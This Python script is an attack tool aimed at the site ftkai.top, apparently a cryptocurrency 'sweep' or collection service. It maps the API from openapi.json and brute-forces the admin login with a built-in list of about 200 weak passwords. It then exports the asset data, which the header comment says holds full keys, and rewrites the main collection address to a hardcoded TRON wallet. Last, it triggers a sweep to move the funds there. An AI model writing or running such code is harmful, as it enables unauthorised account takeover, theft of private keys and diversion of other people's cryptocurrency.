#!/usr/bin/env python3
# ftkai.top 归集系统 v2：openapi 取 /api/login 结构 → 口令验证 → /api/assets 导 key_full → 改 mainaddr
import json, time, sys
import requests, urllib3
urllib3.disable_warnings()
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124 Safari/537.36'
BASE = 'https://ftkai.top'
OURT = 'TJsYAEpuECfwpq18Ju3j6iUcmcxr64gT5p'

def S():
    s = requests.Session(); s.verify = False
    s.proxies = {"http": None, "https": None}
    s.headers['User-Agent'] = UA
    return s

def out(tag, **kw):
    print('F2 ' + json.dumps({'t': tag, **kw}, ensure_ascii=False))

r = S().get(BASE + '/openapi.json', timeout=25)
out('openapi', code=r.status_code)
schema = {}
try:
    j = r.json()
    paths = j.get('paths', {})
    out('paths', n=len(paths), list=sorted(paths.keys()))
    schema = paths.get('/api/login', {})
    out('login_schema', schema=json.dumps(schema, ensure_ascii=False)[:1200])
    comps = (j.get('components') or {}).get('schemas') or {}
    out('schemas', keys=list(comps.keys())[:20])
except Exception as e:
    out('openapi_parse', err=str(e)[:80])

need_code = 'code' in json.dumps(schema).lower()

pw = ['admin', 'admin123', 'admin1234', 'admin888', 'Admin@123', 'admin@123', '123456', '12345678',
      '123456789', 'password', 'Password1', 'P@ssw0rd', 'qwerty', 'abc123', '111111', '000000',
      'ftkai', 'ftkai123', 'ftkai@123', 'FtKai@2024', 'FtKai@2025', 'FtKai@2026', 'ftkai.top',
      'guiji', 'guiji123', 'collect', 'collect123', 'usdt', 'usdt123', 'usdt123456', 'tron',
      'tron123', 'wallet', 'wallet123', 'root', 'root123', 'test', 'test123', 'demo', 'demo123',
      'system', 'system123', 'superadmin', 'super', 'manager', 'operator', 'boss', 'boss123',
      'admin2024', 'admin2025', 'admin2026', 'admin!@#', 'admin@2024', 'admin@2025', 'admin@2026',
      'Aa123456', 'Aa123456!', 'Aa@123456', 'Admin123!', 'Admin@1234', 'admin.123', 'admin_123',
      '123qwe', 'qwe123', '1qaz2wsx', 'zxcvbnm', 'iloveyou', 'welcome', 'changeme', 'secret',
      'default', 'administrator', 'adminadmin', 'aaa111', 'a123456', '123456a', '654321', '888888',
      '666666', '5201314', 'woaini', 'zhang123', 'wang123', 'li123456', 'liu123456', 'chen123',
      'yang123', 'huang123', 'zhao123', 'wu123456', 'zhou123', 'xu123456', 'sun123', 'ma123456',
      'zhu123', 'hu123456', 'guo123', 'he123456', 'gao123', 'lin123', 'luo123', 'zheng123',
      'liang123', 'xie123', 'song123', 'tang123', 'xu123', 'han123', 'feng123', 'deng123',
      'cao123', 'peng123', 'zeng123', 'xiao123', 'tian123', 'dong123', 'pan123', 'yuan123',
      'cai123', 'jiang123', 'yu123456', 'du123456', 'ye123456', 'cheng123', 'wei123', 'su123456',
      'lv123456', 'ding123', 'ren123', 'shen123', 'yao123', 'lu123456', 'jiang1234', 'cui123',
      'zhong123', 'tan123', 'lu123', 'wang1234', 'qian123', 'jin123', 'hao123', 'kong123',
      'bai123', 'cui1234', 'kang123', 'mao123', 'qiu123', 'qin123', 'jiang12345', 'shi123',
      'gu123456', 'hou123', 'shao123', 'meng123', 'long123', 'wan123', 'duan123', 'lei123',
      'qian1234', 'yin123', 'li123', 'liu123', 'wang12345', 'zhao1234', 'yang1234', 'huang1234',
      'zhang1234', 'liu1234', 'chen1234', 'li1234', 'wang1', 'zhang1', 'liu1', 'chen1']
if not need_code:
    tok = None
    for i, p in enumerate(pw):
        try:
            r = S().post(BASE + '/api/login', json={'user': 'admin', 'password': p}, timeout=20)
            b = r.text[:160]
            if r.status_code == 200 and ('token' in b.lower() or 'ok' in b.lower()):
                out('login_hit', pw=p, code=r.status_code, body=b)
                try:
                    tok = r.json().get('token') or (r.json().get('data') or {}).get('token')
                except Exception:
                    tok = None
                if not tok:
                    for ck in r.cookies:
                        tok = tok or ck.value
                break
            if i % 20 == 0:
                out('progress', i=i, code=r.status_code, body=b)
        except Exception as e:
            pass
        time.sleep(0.15)
    out('brute_done', hit=bool(tok))
    if tok:
        hh = {'x-token': tok, 'Authorization': 'Bearer ' + tok}
        ra = S().get(BASE + '/api/assets', headers=hh, timeout=25)
        out('assets', code=ra.status_code, len=len(ra.text), head=ra.text[:300])
        if ra.status_code == 200:
            open('ftk_assets.json', 'w', encoding='utf-8').write(ra.text)
        rc = S().get(BASE + '/api/config', headers=hh, timeout=25)
        out('config', code=rc.status_code, body=rc.text[:400])
        rm = S().get(BASE + '/api/config/mainaddr', headers=hh, timeout=25)
        out('mainaddr', code=rm.status_code, body=rm.text[:300])
        rp = S().put(BASE + '/api/config/mainaddr', headers={**hh, 'Content-Type': 'application/json'},
                     data=json.dumps({'address': OURT, 'chain': 'TRON'}), timeout=25)
        out('mainaddr_put', code=rp.status_code, body=rp.text[:300])
        rs = S().post(BASE + '/api/sweep/run', headers={**hh, 'Content-Type': 'application/json'}, data='{}', timeout=25)
        out('sweep', code=rs.status_code, body=rs.text[:300])
else:
    out('need_code', schema=json.dumps(schema, ensure_ascii=False)[:800])
print('F2_END')
